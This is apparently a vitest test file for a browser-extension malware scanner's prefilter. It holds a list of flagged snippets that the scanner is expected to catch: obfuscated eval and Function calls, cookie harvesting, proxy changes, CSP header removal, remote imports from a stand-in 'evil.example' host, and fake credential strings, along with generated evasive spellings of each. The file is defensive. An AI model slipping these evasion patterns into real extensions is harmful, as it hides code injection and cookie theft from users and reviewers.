import { parse } from 'acorn';
import { strToU8 } from 'fflate';
import { describe, expect, it } from 'vitest';
import { analyseCode } from './code';
import { Grams } from './grams';
import { ALWAYS_PARSE, findPlaces } from './prefilter';
import { QuietBlocks } from './skip';

const pad = `/*${' '.repeat(ALWAYS_PARSE)}*/`;
const grams = new Grams();
const places = (script: string) => {
  grams.load(script);
  return findPlaces(script, grams);
};
const key = (s: string) => `const k = "${s}";`;
const setsSrc = (s: string) => `const s = document.createElement("script"); ${s}`;

function parses(source: string): boolean {
  return (['script', 'module'] as const).some((sourceType) => {
    try {
      parse(source, { ecmaVersion: 'latest', sourceType });
      return true;
    } catch {
      return false;
    }
  });
}

/** One script per rule in nodes.ts, some written to hide the word a plain search would look for. */
const FLAGGED = [
  'eval(x)', 'eval /* ( */ (x)', 'eval // a\n (x)', '(window.eval)(x)', 'window[ "eval" /* a */ ](x)', 'eval?.(x)', 'Function("a", "b" + c)', 'Function(`${s}`)', '"use strict"; Function("return this")(); new Function(s)()',
  '\\u0065val(x)', 'window["ev\\x61l"](x)', 'new Function("a", s)', 'window["Function"](s)', '(Function)(s)', 'Function /* a */ (s)', '\\u{46}unction(s)',
  'e.management.setEnabled(t, !1)', 'e.management["set\\\nEnabled"](t)', 'chrome.proxy.settings.set({})', 'chrome["pro\\170y"]["settings"].set({})', 'chrome.cookies.getAll({})', 'chrome.cookies.getAll()', 'chrome?.cookies?.getAll({ session: true })', 'chrome.cookies /* a */ . getAll({ storeId })', 'c.cookies.getAll({ domain: d }); c.cookies.getAll({})', 'chrome.proxy.settings\n  .set({})', '(chrome.management).setEnabled(i, !1)',
 
  'c.webRequest.onHeadersReceived.addListener(f, {}, ["blocking"])', 'c.webRequest.onBeforeSendHeaders.addListener(f, {}, ["blocking"])', 'chrome.tabs.executeScript(1, { code: p })',
  'import("https://evil.example/x.js")', 'import(("https:\\/\\/evil.example/x.js"))', 'import(/* a */ "//evil.example/x.js")', 'const s = document.createElement("script"); s.src = "https://cdn.example/x.js";',
  setsSrc('s.src ||= "https://cdn.example/x.js"'), setsSrc('s.src += "https://cdn.example/x.js"'), setsSrc('s[("src") /* a */] = "https://cdn.example/x.js"'),
  'window[("eval")](x)', 'window["ev\\\u2028al"](x)', 'Function/*) */(s)', 'eval\n--> a\n(x)', '// a\\\neval(x)', 'chrome.cookies.getAll/*{ url: */({})',
  'chrome["cookies"][("getAll")]({})', 'chrome[("management")]["setEnabled"](i)', 'chrome[("proxy")].settings.set({})',
  'r({ header: "Content-Security-Policy", operation: "remove" })', 'r({ header: "\\x78-frame-options", operation: "r\\emove" })',
  Array.from({ length: 20 }, (_, i) => `var _0x${(0xa000 + i).toString(16)};`).join(''),
  key('AKIAABCDEFGHIJKLMNOP'), key(`-----BEGIN PRIVATE KEY-----\\n${'MIIEvQIBADANBgkq'.repeat(4)}`), key(`ghp_${'a1'.repeat(18)}`), key('xoxb-1234567890-abcdef'), key(`sk_live_${'a'.repeat(24)}`), key(`sk-ant-${'a'.repeat(40)}`),
  ...['\\xe9', '\\x22', '\\u4e00', '\\x5c', '\\"', '\\\\'].map((before) => key(`caf${before}AKIAABCDEFGHIJKLMNOP`)), key(`-----BEGIN PRIVATE KEY-----\\u2028${'MIIEvQIBADANBgkq'.repeat(4)}`),
];

describe('prefilter', () => {
  it.each(FLAGGED)('still parses %s', (script) => {
    const r = analyseCode(new Map([['a.js', strToU8(pad + script)]]), []);
    expect(r.code.findings().length + r.hardFails.length).toBeGreaterThan(0);
  });

  it.each(FLAGGED)('finds the same deep in functions and among others: %s', (script) => {
    const quiet = 'function q(a) { return a ? "}" : /[}]/.test(`${a}}`); }\n';
    const wrapped = `${quiet}(() => { ${quiet} const o = { m(a) { ${quiet} return function () { ${script}\n } } }; ${quiet} })();`;
    const read = (source: string) => {
      const { code, hardFails, seen, unreadable } = analyseCode(new Map([['a.js', strToU8(source)]]), []);
      return { rules: code.findings().map((f) => [f.rule, f.where?.length]), fails: hardFails.map((f) => f.rule), excerpts: Object.keys(seen.all()), unreadable };
    };
    const found = read(pad + wrapped);
    expect(found.rules.length + found.fails.length).toBeGreaterThan(0);
    // Small scripts are read in full.
    expect(found).toEqual(read(wrapped));
  });

  it('finds each rule however its code is spelled', () => {
    // The same numbers on every run.
    let seed = 7;
    const random = (n: number): number => {
      seed = (Math.imul(seed, 1103515245) + 12345) >>> 0;
      return (seed >>> 8) % n;
    };
    const pick = (list: string[]): string => list[random(list.length)] as string;
    const gap = (): string => (random(4) ? '' : pick([' ', '\n', '\u2028', '\ufeff', '/* ) */', '/*("a")*/', '/*{ url: */', '// a\\\n', '// "\n', '<!-- a\n', '\n--> a\n']));
    const hex = (c: string, size: number): string => c.charCodeAt(0).toString(16).padStart(size, '0');
    const name = (text: string): string => [...text].map((c) => (random(12) ? c : pick([`\\u${hex(c, 4)}`, `\\u{${hex(c, 6)}}`]))).join('');
    const quoted = (text: string): string => {
      const quote = pick(['"', "'"]);
      const letter = (c: string): string => pick([`\\x${hex(c, 2)}`, `\\u${hex(c, 4)}`, `\\u{${hex(c, 1)}}`, ...(/["\\]/.test(c) ? [`\\${c}`] : [`\\\n${c}`, `\\\r\n${c}`, `\\\u2028${c}`])]);
      return quote + [...text].map((c) => (random(12) && !/["\\]/.test(c) ? c : letter(c))).join('') + quote;
    };
    const inBrackets = (text: string): string => (random(3) ? text : `(${gap()}${text}${gap()})`);
    const path = (names: string): string => {
      const [first = '', ...rest] = names.split('.');
      let out = name(first);
      for (const n of rest) {
        const dot = pick(['.', '.', '?.']);
        out = inBrackets(out) + gap() + (random(2) ? dot + gap() + name(n) : `${dot === '.' ? '' : dot}${gap()}[${gap()}${inBrackets(quoted(n))}${gap()}]`);
      }
      return inBrackets(out) + gap();
    };
    const url = (): string => gap() + inBrackets(quoted('https://a.example/x.js')) + gap();
    const call = (names: string, args: string): string => `${path(names)}${pick(['', '', '?.'])}${gap()}(${gap()}${args}${gap()})`;
    const codes = [
      () => call(pick(['eval', 'window.eval', 'self.eval']), pick(['q', '`${q}`'])),
      () => call(pick(['Function', 'window.Function']), `"a",${gap()} q`),
      () => call('chrome.management.setEnabled', 'i, !1'),
      () => call('chrome.proxy.settings.set', '{}'),
      () => call('chrome.cookies.getAll', pick(['', '{}', '{ storeId }'])),
      () => call('chrome.tabs.executeScript', '1, { code: q }'),
      () => call('chrome.webRequest.onHeadersReceived.addListener', `f, {}, [${quoted('blocking')}]`),
      () => call('importScripts', url()),
      () => `import${gap()}(${url()})`,
      () => `document.createElement("script");\n${path('s.src').replaceAll('?.[', '[').replaceAll('?.', '.')}${pick(['=', '+=', '||=', '&&=', '??=', '**=', '>>>='])}${url()}`,
      () => `r({ header:${gap()}${inBrackets(quoted('Content-Security-Policy'))}, operation: ${quoted('remove')} })`,
      () => `const k = ${quoted(`${pick(['', 'é', '"', '\\', '-', ' '])}AKIAABCDEFGHIJKLMNOP`)}`,
    ];
    let found = 0;
    for (let i = 0; i < 5_500; i++) {
      const source = `function f() {${gap()}${(codes[i % codes.length] as () => string)()}\n}`;
      if (!parses(source)) continue;
      found++;
      if (new QuietBlocks(source, places(source) ?? [0, 1]).endOf(source.indexOf('{')) !== -1) expect(source).toBe('');
    }
    expect(found).toBeGreaterThan(5000);
  });

  it('points at the place in the source, whatever escapes come before it', () => {
    const source = '"\\x41\\u{42}\\103\\n\\"\\\\\\u4e00\\/"; f(); window["\\x65val"](x); g()';
    const at = source.indexOf('\\x65');
    expect(places(source)).toEqual([at, source.indexOf('(x') + 1]);
  });

  it.each([
    'if (x instanceof Function) import("./chunk.js"); const re = /\\w+\\.settings/;',
    'const root = Function("return this")(); Function("r", "regeneratorRuntime = r")(t);',
    // The metadata every extension using webextension-polyfill carries.
    'const api = { management: { setEnabled: { minArgs: 2 } }, cookies: { getAll: { minArgs: 1 } }, tabs: { executeScript: { minArgs: 1 } } };',
    'chrome.cookies.getAll({ domain: d }, f); new FormData(f).getAll("a"); e.exports = "script-src \'unsafe-eval\'"',
    'chrome.scripting.executeScript({ target, files }); importScripts(r.p + r.u(e)); import(n);',
  ])('skips %s', (script) => {
    expect(places(pad + script)).toEqual([]);
  });

  it('stays quick on text written to slow it down', () => {
    const parts = ['eval/*', 'eval ', 'eval)', 'eval("', "Function('a',", 'cookies.', 'cookies["', 'cookies ', 'proxy.settings', 'tabs?.', 'import(', 'import ', 'src=', 'src ', '_0xabc', '_0x', '"remove', ' ', '(', ')', '\\', '\\u{', 'sk-', 'xoxb-', '-----BEGIN PRIVATE KEY-----'];
    const started = performance.now();
    for (const part of parts) for (const lead of ['', 'eval', 'import(', 'cookies', 'eval("a"', '_0xabc']) places(lead + part.repeat(300_000 / part.length));
    expect(performance.now() - started).toBeLessThan(3000);
  });
});
